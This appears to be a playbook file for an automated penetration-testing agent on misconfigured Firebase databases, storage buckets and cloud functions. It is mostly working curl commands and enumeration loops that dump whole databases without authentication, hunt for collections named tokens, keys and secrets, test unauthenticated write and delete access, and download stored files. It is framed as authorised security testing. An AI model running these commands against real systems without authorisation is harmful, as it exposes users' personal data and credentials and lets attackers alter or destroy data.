# Firebase / Realtime Database Misconfiguration

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=firebase&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

Firebase Realtime Database and Firestore are Google's NoSQL cloud databases used extensively
in mobile and web apps. Misconfigured security rules allow unauthenticated users to read,
write, or delete entire databases. This is one of the most common and highest-impact
misconfigurations in modern applications.

## When to Use

- Application uses Firebase (check JS source for `firebase`, `firebaseio.com`)
- Mobile app decompilation reveals Firebase config (API key, project ID, database URL)
- URLs matching `*.firebaseio.com` or `*.firebaseapp.com` observed

## Phase 1 — Discovery

```bash
# Find Firebase config in page source
curl -s "$TARGET" | grep -oP 'firebase[a-zA-Z]*\.com[^"]*|apiKey["\s:]*"[^"]*"|databaseURL["\s:]*"[^"]*"'

# Common Firebase config object
curl -s "$TARGET" | grep -A10 "firebaseConfig"

# Check JS bundles for Firebase
curl -s "$TARGET/main.js" | grep -oP 'https://[a-z0-9-]+\.firebaseio\.com'
curl -s "$TARGET/main.js" | grep -oP '"[a-z0-9-]+-[a-z0-9]+\.firebaseapp\.com"'

# Mobile app: extract from APK
# strings app.apk | grep -i firebase
# strings app.apk | grep -oP 'https://[a-z0-9-]+\.firebaseio\.com'
```

## Phase 2 — Test Database Access

```bash
# Firebase Realtime Database — read entire database
PROJECT="target-app-id"
curl -s "https://$PROJECT.firebaseio.com/.json"
# If returns data → CRITICAL: entire database readable without auth

# Read specific paths
curl -s "https://$PROJECT.firebaseio.com/users.json"
curl -s "https://$PROJECT.firebaseio.com/orders.json"
curl -s "https://$PROJECT.firebaseio.com/messages.json"
curl -s "https://$PROJECT.firebaseio.com/admin.json"
curl -s "https://$PROJECT.firebaseio.com/config.json"

# Check if write is enabled (use a non-destructive test path)
curl -s -X PUT "https://$PROJECT.firebaseio.com/security_test.json" \
  -d '{"test":"security_audit","timestamp":"'$(date -u +%FT%TZ)'"}'
# If returns the data → write access without auth

# Check if delete is enabled
curl -s -X DELETE "https://$PROJECT.firebaseio.com/security_test.json"

# Firestore REST API
curl -s "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents/users"
```

## Phase 3 — Enumerate Collections

```bash
PROJECT="target-app-id"

# Common collection names
for coll in users accounts orders transactions messages chats payments \
  profiles settings config admin logs sessions tokens keys secrets; do
  RESP=$(curl -s "https://$PROJECT.firebaseio.com/$coll.json" | head -c 100)
  if [ "$RESP" != "null" ] && [ "$RESP" != '{"error":"Permission denied"}' ]; then
    echo "FOUND: $coll → $RESP..."
  fi
done

# Firestore collections
for coll in users accounts orders transactions messages; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents/$coll")
  echo "$coll → $CODE"
done
```

## Phase 4 — Firebase Storage Buckets

```bash
PROJECT="target-app-id"

# Check storage bucket access
curl -s "https://firebasestorage.googleapis.com/v0/b/$PROJECT.appspot.com/o"
# If returns file listing → storage bucket is publicly readable

# Try to list files
curl -s "https://firebasestorage.googleapis.com/v0/b/$PROJECT.appspot.com/o" | \
  python3 -c "import json,sys; [print(i['name']) for i in json.load(sys.stdin).get('items',[])]" 2>/dev/null

# Download specific files
curl -s "https://firebasestorage.googleapis.com/v0/b/$PROJECT.appspot.com/o/uploads%2Fsecret.pdf?alt=media"
```

## Phase 5 — Cloud Functions Discovery

```bash
PROJECT="target-app-id"
REGION="us-central1"

# Common cloud function names
for func in api login register createUser deleteUser processPayment \
  webhook callback admin export backup; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://$REGION-$PROJECT.cloudfunctions.net/$func")
  echo "$func → $CODE"
done
```

## Phase 6 — Validation

```bash
# Full test through recording proxy
curl -s "https://$PROJECT.firebaseio.com/.json" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem | head -c 500

# Document: what data is exposed, can we write, can we delete
# Count records to demonstrate scale of exposure
curl -s "https://$PROJECT.firebaseio.com/users.json" | \
  python3 -c "import json,sys; d=json.load(sys.stdin); print(f'Records: {len(d) if isinstance(d,dict) else \"unknown\"}')"
```

## Severity Classification

| Finding | Severity |
|---|---|
| Full database read (PII, credentials, payment data) | Critical |
| Write access to database (data manipulation) | Critical |
| Delete access (data destruction) | Critical |
| Storage bucket listing with sensitive files | High |
| Partial read access (non-sensitive collections) | Medium |
| Firebase config exposed but database properly secured | Informational |

## References

- HackTricks: Firebase Realtime Database
- Appthority research: thousands of Firebase DBs exposed
- Google: Firebase Security Rules documentation
- Comparitech study: 4.8% of Firebase apps have misconfigured databases

## Handoff

After confirming Firebase misconfiguration:
- If PII exposed → document data types and record count
- If write access → document with non-destructive proof
- Chain with `cloud-bucket-enum` for storage bucket findings
- Run `triage-validation` on the finding
